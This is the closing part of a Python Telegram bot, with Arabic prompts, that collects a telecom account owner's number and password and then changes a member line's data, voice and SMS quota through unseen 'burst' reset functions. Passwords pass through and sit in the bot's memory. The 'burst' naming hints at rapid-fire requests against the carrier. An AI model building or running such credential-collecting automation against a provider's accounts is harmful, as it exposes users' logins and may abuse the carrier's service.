async def sq_got_member(update: Update, context: ContextTypes.DEFAULT_TYPE):
    USER_DATA[update.effective_user.id]["sq_member"] = update.message.text.strip()
    await update.message.reply_text("ادخل الكوتا الجديدة (MI Voice SMS) مفصولين بمسافة (مثال: 1 1 0):")
    return ASK_SQ_QUOTA


async def sq_got_quota(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = update.message.text.strip().split()
    if len(text) != 3:
        await update.message.reply_text("❌ لازم 3 أرقام (MI Voice SMS).")
        return ASK_SQ_QUOTA

    uid = update.effective_user.id
    data = USER_DATA.get(uid, {})
    owner = data.get("sq_owner")
    pwd = data.get("sq_pass")
    member = data.get("sq_member")
    quota_vals = {"mi": text[0], "voice": text[1], "sms": text[2]}

    msg = await update.message.reply_text("⏳ جاري تسجيل الدخول وتنفيذ الطلب...")
    current_loop = asyncio.get_running_loop()

    def run_set_quota():
        try:
            tokens = get_tokens(owner, pwd, target_count=1)
            if not tokens:
                asyncio.run_coroutine_threadsafe(
                    msg.edit_text("❌ فشل تسجيل الدخول. تأكد من الرقم والباسورد."),
                    current_loop,
                )
                return

            stop_event = threading.Event()
            log_msgs = []

            def log_fn(m):
                log_msgs.append(m)

            success = reset_members_burst(owner, [member], quota_vals, tokens, stop_event, log_fn, label="تعديل كوتا")

            final_text = (
                f"✅ تم تعديل كوتا الرقم `{member}` إلى ({quota_vals['mi']}م | {quota_vals['voice']}د | {quota_vals['sms']}ر) بنجاح."
                if success
                else "❌ فشل تعديل الكوتا. تأكد من الرقم."
            )
            asyncio.run_coroutine_threadsafe(
                msg.edit_text(final_text, parse_mode=ParseMode.MARKDOWN),
                current_loop,
            )
        except Exception as e:
            asyncio.run_coroutine_threadsafe(
                msg.edit_text(f"❌ حدث خطأ: {e}"),
                current_loop,
            )

    threading.Thread(target=run_set_quota, daemon=True).start()

    return ConversationHandler.END


def build_stop_keyboard():
    return InlineKeyboardMarkup([[InlineKeyboardButton("🛑 إيقاف", callback_data="stop_process")]])


async def stop_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer("جاري الإيقاف...")
    ev = context.user_data.get("stop_event") or ACTIVE_RUNS.get(q.from_user.id)
    if ev:
        ev.set()


async def cancel_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    return ConversationHandler.END


def main():
    load_allowed()
    app = Application.builder().token(BOT_TOKEN).build()

    conv_run = ConversationHandler(
        entry_points=[CommandHandler("run", run_cmd)],
        states={
            ASK_OWNER: [MessageHandler(filters.TEXT & ~filters.COMMAND, got_owner)],
            ASK_PASSWORD: [MessageHandler(filters.TEXT & ~filters.COMMAND, got_password)],
            ASK_RESET_FIRST: [CallbackQueryHandler(got_reset_choice, pattern="^reset_(yes|no)$")],
        },
        fallbacks=[CommandHandler("cancel", cancel_cmd)],
    )

    conv_setquota = ConversationHandler(
        entry_points=[CommandHandler("setquota", set_quota_cmd)],
        states={
            ASK_SQ_OWNER: [MessageHandler(filters.TEXT & ~filters.COMMAND, sq_got_owner)],
            ASK_SQ_PASS: [MessageHandler(filters.TEXT & ~filters.COMMAND, sq_got_pass)],
            ASK_SQ_MEMBER: [MessageHandler(filters.TEXT & ~filters.COMMAND, sq_got_member)],
            ASK_SQ_QUOTA: [MessageHandler(filters.TEXT & ~filters.COMMAND, sq_got_quota)],
        },
        fallbacks=[CommandHandler("cancel", cancel_cmd)],
    )

    app.add_handler(CommandHandler("start", start))
    app.add_handler(conv_run)
    app.add_handler(conv_setquota)
    app.add_handler(CallbackQueryHandler(stop_callback, pattern="^stop_process$"))

    print("🤖 البوت شغال...")
    app.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
